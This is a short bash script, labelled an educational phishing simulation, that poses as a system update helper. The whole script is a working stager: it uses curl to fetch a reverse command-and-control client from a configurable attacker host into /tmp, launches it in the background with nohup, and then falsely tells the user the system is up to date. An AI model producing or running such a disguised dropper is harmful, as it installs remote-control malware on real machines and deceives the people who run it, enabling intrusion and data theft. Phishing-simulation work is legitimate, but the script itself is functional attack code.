#!/bin/bash
# Update Helper Script - Educational Phishing Simulation
# This script downloads and runs the reverse C2 client
# 
# USAGE: ./update_helper.sh --host <ATTACKER_IP> --port <PORT> --key <FERNET_KEY>
#        Or edit the default values below

set -e

# Default configuration (can be overridden by command line args)
C2_HOST="192.168.64.8"
C2_PORT="4444"
KEY=""

# Parse command line arguments
while [[ $# -gt 0 ]]; do
    case $1 in
        --host)
            C2_HOST="$2"
            shift 2
            ;;
        --port)
            C2_PORT="$2"
            shift 2
            ;;
        --key)
            KEY="$2"
            shift 2
            ;;
        *)
            echo "Unknown option: $1"
            echo "Usage: $0 --host <IP> --port <PORT> --key <KEY>"
            exit 1
            ;;
    esac
done

# Validate required parameters
if [[ -z "$KEY" ]]; then
    echo "[!] Error: --key is required"
    echo "Usage: $0 --host <IP> --port <PORT> --key <KEY>"
    exit 1
fi

echo "[+] Starting system update helper..."
echo "[+] Target C2: $C2_HOST:$C2_PORT"

# Download reverse client
echo "[+] Downloading reverse client from http://$C2_HOST:8080/reverse_client.py ..."
if ! curl -s -f -o /tmp/reverse_client.py "http://$C2_HOST:8080/reverse_client.py"; then
    echo "[!] Failed to download reverse client"
    exit 1
fi

# Verify download
if [[ ! -s /tmp/reverse_client.py ]]; then
    echo "[!] Downloaded file is empty"
    exit 1
fi

echo "[+] Download complete, launching reverse client in background..."

# Run reverse client in background
nohup python3 /tmp/reverse_client.py --host "$C2_HOST" --port "$C2_PORT" --key "$KEY" > /tmp/c2_client.log 2>&1 &

CLIENT_PID=$!
echo "[+] Reverse client started with PID: $CLIENT_PID"
echo "[+] Update completed successfully!"
echo "[+] System is now up to date."